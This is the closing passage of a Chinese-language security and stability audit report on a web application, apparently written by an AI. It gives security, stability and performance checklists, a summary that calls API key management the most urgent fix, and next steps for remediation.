- 添加单元测试（覆盖率目标: 60%）
- 配置CI/CD自动化
- 实施代码质量检查（ESLint, Prettier）
- 性能监控和优化
- 用户反馈收集和分析

---

## 七、附录

### A. 安全检查清单

- [ ] 所有敏感信息使用环境变量
- [ ] .env文件在.gitignore中
- [ ] 没有硬编码的密钥和密码
- [ ] 实施了Row Level Security (RLS)
- [ ] API调用有Rate Limiting
- [ ] 所有用户输入都经过验证
- [ ] 配置了Content Security Policy
- [ ] 实施了HTTPS
- [ ] 会话管理安全（自动刷新、安全登出）
- [ ] 错误消息不泄露内部细节

### B. 稳定性检查清单

- [ ] API调用有超时设置
- [ ] 实施了重试机制
- [ ] 有降级策略
- [ ] 数据库查询有分页
- [ ] LocalStorage有容量管理
- [ ] 实施了健康检查
- [ ] 有数据备份策略
- [ ] 配置了错误监控（Sentry）
- [ ] 有日志记录机制
- [ ] 资源使用有限制

### C. 性能检查清单

- [ ] 实施了响应缓存
- [ ] 静态资源有CDN
- [ ] 图片经过优化
- [ ] 实施了懒加载
- [ ] 代码分割和Tree Shaking
- [ ] Gzip压缩已启用
- [ ] 数据库查询优化
- [ ] 使用了Web Workers
- [ ] 减少了不必要的重渲染
- [ ] 监控了性能指标

---

## 八、总结

本次审计发现了多个需要立即关注的安全和稳定性问题。**最紧急的是API密钥管理问题**，需要在24小时内修复。建议按照优先级计划逐步实施改进措施。

完成所有P0和P1级别的修复后，系统的安全性和稳定性将显著提升，预计评级可达到：
- **安全性**: 8.5/10
- **稳定性**: 9/10

**下一步行动**:
1. 立即召开技术会议，分配任务
2. 建立每日站会，追踪修复进度
3. 第1周结束时进行安全复审
4. 第4周进行全面的渗透测试

---

**报告编制**: Claude AI系统架构师
**复审建议**: 每季度进行一次全面审计
**联系方式**: 如有疑问，请查阅详细技术文档或联系开发团队
